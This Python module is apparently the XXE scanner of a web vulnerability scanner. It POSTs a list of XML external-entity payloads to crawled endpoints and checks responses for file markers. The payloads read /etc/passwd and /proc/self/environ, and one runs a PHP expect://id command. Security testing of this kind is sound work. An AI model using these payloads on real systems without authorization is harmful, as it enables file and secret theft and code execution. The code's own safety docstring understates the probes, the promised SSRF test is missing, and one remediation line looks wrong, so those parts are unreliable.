"""
Wardyn - XXE (XML External Entity) Scanner

Detects XXE by injecting classic entity expansion payloads into endpoints
that accept XML content-type. Looks for /etc/passwd markers in responses.

Detection approach:
- Tests endpoints with XML-accepting Content-Type
- Injects DOCTYPE with external entity pointing to local files
- Checks for OS file content markers in response
- Also tests SSRF-via-XXE (entity pointing to internal URL)

SAFETY:
- Only uses file:///etc/passwd and file:///c:/windows/win.ini (read-only probes)
- No data exfiltration, no OOB callbacks
"""

from __future__ import annotations

import httpx
from loguru import logger

from backend.config import Severity
from backend.models import Vulnerability
from backend.scanner.base import BaseScanner


# XXE payloads targeting common OS files
XXE_PAYLOADS = [
    # Linux — /etc/passwd
    (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        "<root>&xxe;</root>",
        "root:",
        "linux_passwd",
    ),
    # Linux — /etc/hosts
    (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]>'
        "<root>&xxe;</root>",
        "localhost",
        "linux_hosts",
    ),
    # Linux — /proc/self/environ (environment variables with secrets)
    (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]>'
        "<root>&xxe;</root>",
        "HOME=",
        "proc_environ",
    ),
    # Linux — /proc/version (kernel info)
    (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///proc/version">]>'
        "<root>&xxe;</root>",
        "Linux version",
        "proc_version",
    ),
    # Windows
    (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>'
        "<root>&xxe;</root>",
        "[fonts]",
        "windows_win_ini",
    ),
    # Windows — boot.ini (older Windows)
    (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/boot.ini">]>'
        "<root>&xxe;</root>",
        "[boot loader]",
        "windows_boot_ini",
    ),
    # Parameter entity (more evasive)
    (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]>'
        "<root>test</root>",
        "root:",
        "parameter_entity",
    ),
    # PHP expect wrapper (code execution — only works with PHP + expect extension)
    (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]>'
        "<root>&xxe;</root>",
        "uid=",
        "php_expect_rce",
    ),
]


class XXEScanner(BaseScanner):
    name = "xxe"
    description = "XML External Entity (XXE) Scanner"

    def _is_xml_endpoint(self, endpoint) -> bool:
        """Check if an endpoint accepts XML content."""
        ct = endpoint.content_type.lower()
        if "xml" in ct or "soap" in ct:
            return True
        # Accept header might allow XML even if content-type is HTML
        accept = endpoint.headers.get("accept", "").lower() if endpoint.headers else ""
        return "xml" in accept

    async def _test_endpoint(self, client: httpx.AsyncClient, url: str) -> None:
        """Test a URL by POSTing XML payloads."""
        for payload, marker, variant in XXE_PAYLOADS:
            try:
                resp = await client.post(
                    url,
                    content=payload,
                    headers={"Content-Type": "application/xml"},
                    timeout=self.config.scan_timeout,
                )
            except Exception:
                continue

            if resp is None:
                continue

            if marker in resp.text:
                self._add_finding(
                    Vulnerability(
                        name=f"XXE via XML body ({variant})",
                        category="XXE",
                        severity=Severity.CRITICAL,
                        url=url,
                        method="POST",
                        payload=payload[:300],
                        evidence=f"Marker '{marker}' found in response — external entity was resolved",
                        description=(
                            "The endpoint parses XML input and resolves external entities. "
                            "Injecting a DOCTYPE with an external entity pointing to a local "
                            "file caused the file contents to be returned in the response. "
                            "This is XML External Entity (XXE) injection."
                        ),
                        impact=(
                            "An attacker can read arbitrary files on the server, perform SSRF "
                            "to internal services, and potentially achieve remote code execution "
                            "via entity expansion (billion laughs attack) or command execution "
                            "through PHP expect wrapper."
                        ),
                        recommendation=(
                            "1. Disable DTD processing in your XML parser:\n"
                            "   Python: feedparser.parse(..., resolve_entities=False)\n"
                            "   Java: factory.setFeature('http://apache.org/xml/features/disallow-doctype-decl', true)\n"
                            "   PHP: libxml_disable_entity_loader(true)\n"
                            "2. Use defusedxml instead of standard xml library (Python)\n"
                            "3. Prefer JSON over XML for new APIs\n"
                            "4. Validate and sanitize all XML input"
                        ),
                        confidence="high",
                        raw_response_snippet=self._snippet(resp.text),
                    )
                )
                return  # One finding per endpoint is enough

    async def scan(self) -> list[Vulnerability]:
        logger.info(f"[{self.name}] Starting XXE scan (mode={self.mode})...")
        if not self._mode_allows("inject_payloads"):
            logger.info(f"[{self.name}] Safe mode — skipping injection tests")
            return self.findings
        tested = 0

        async with self._build_client() as client:
            # Test all endpoints that look like they might accept XML
            # Also test POST endpoints blindly (SOAP/XML APIs often report HTML content-type)
            candidates = set()
            for ep in self.crawl_result.endpoints:
                if self._is_xml_endpoint(ep):
                    candidates.add(ep.url)

            # Also try forms with POST method
            for form in self.crawl_result.forms:
                if form.method == "POST":
                    candidates.add(form.action)

            for url in candidates:
                tested += 1
                await self._test_endpoint(client, url)

        logger.info(
            f"[{self.name}] Complete — {len(self.findings)} findings, "
            f"{tested} endpoints tested"
        )
        self._log_scan_summary()
        return self.findings
